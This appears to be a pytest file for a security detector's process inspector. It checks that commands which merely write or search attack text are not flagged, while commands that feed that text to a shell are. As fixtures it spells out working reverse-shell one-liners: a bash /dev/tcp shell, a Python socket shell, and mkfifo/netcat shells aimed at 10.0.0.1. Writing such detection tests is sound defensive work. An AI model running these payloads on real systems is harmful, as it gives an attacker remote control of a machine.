"""Text a shell only writes, searches or prints is not a command it runs."""


from __future__ import annotations

import pytest

from aegisx_api.detection.defaults import create_default_engine
from aegisx_api.protect.procscan import ProcessInspector, ProcessVerdict, ProcInfo

INSPECTOR = ProcessInspector(create_default_engine(), scan_code=False)
T = "/dev/" + "tcp"
RS = f"bash -i >& {T}/10.0.0.1/4444 0>&1"
PY = ("import socket,subprocess,os\ns=socket.socket();s.connect(('10.0.0.1',9))\n"
      "os.dup2(s.fileno(),0)\nsubprocess.call(['/bin/sh','-i'])")
FIFO = "mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 10.0.0.1 9 > /tmp/f"


def _inspect(payload: str) -> ProcessVerdict:
    argv = ["bash", "-c", payload]
    return INSPECTOR.inspect(ProcInfo(4242, 1, 1000, 1, "/usr/bin/bash", argv, "/srv"))


@pytest.mark.parametrize("payload", [
    f"cat > test_rs.py <<'EOF'\n{PY}\nEOF\nruff check test_rs.py",
    f"cat >> notes.md <<EOF\nExample: {RS}\n{FIFO}\nEOF",
    f"tee demo.sh <<-'EOF' >/dev/null\n{RS}\nEOF",
    f"eval 'cat > t.py <<'\"'\"'EOF'\"'\"'\n{PY}\n{FIFO}\nEOF\necho done'",  # tool wrapper
    f"grep -rn '{RS}' /var/log",
    f"git commit -m \"detect {RS}\"",
    f"echo '{FIFO}' > README.txt",
    f"rg \"nc 10.0.0.1 9 | sh\" docs && echo \"{RS}\"",
])
def test_writing_or_searching_for_attack_text_never_pauses_or_asks(payload: str) -> None:
    verdict = _inspect(payload)
    assert verdict.score < 60, [(f.rule_id, f.score) for f in verdict.findings]


@pytest.mark.parametrize("payload", [
    f"bash <<'EOF'\n{RS}\nEOF",
    f"cat <<'EOF' | bash\n{RS}\nEOF",
    f"cat > x <<EOF\nhello\nEOF\n{RS}",            # a real command after a heredoc
    f"echo ok; {RS}",
    f"cat > /tmp/n <<EOF\n$({RS})\nEOF",            # expansion runs while writing
    f"echo \"$({RS})\"",
    f"echo '{RS}' | bash",
    "true & nc 10.0.0.1 9 -e /bin/sh",              # a lone & separates commands too
    FIFO,
])
def test_text_that_reaches_a_shell_is_still_runtime_evidence(payload: str) -> None:
    verdict = _inspect(payload)
    assert verdict.runtime_score >= 70, [(f.rule_id, f.score) for f in verdict.findings]


def test_program_fed_to_an_interpreter_alerts_but_is_not_paused() -> None:
    verdict = _inspect(f"python3 - <<'EOF'\n{PY}\nEOF")
    assert verdict.score >= 90 and verdict.runtime_score < 90
    assert any(f.rule_id == "CODE:SCRIPT_SOCKET_SHELL" for f in verdict.findings)


def test_long_heredoc_cannot_hide_the_command_after_it() -> None:
    padding = "x" * 20000
    assert _inspect(f"cat > /tmp/p <<EOF\n{padding}\nEOF\n{RS}").runtime_score >= 90
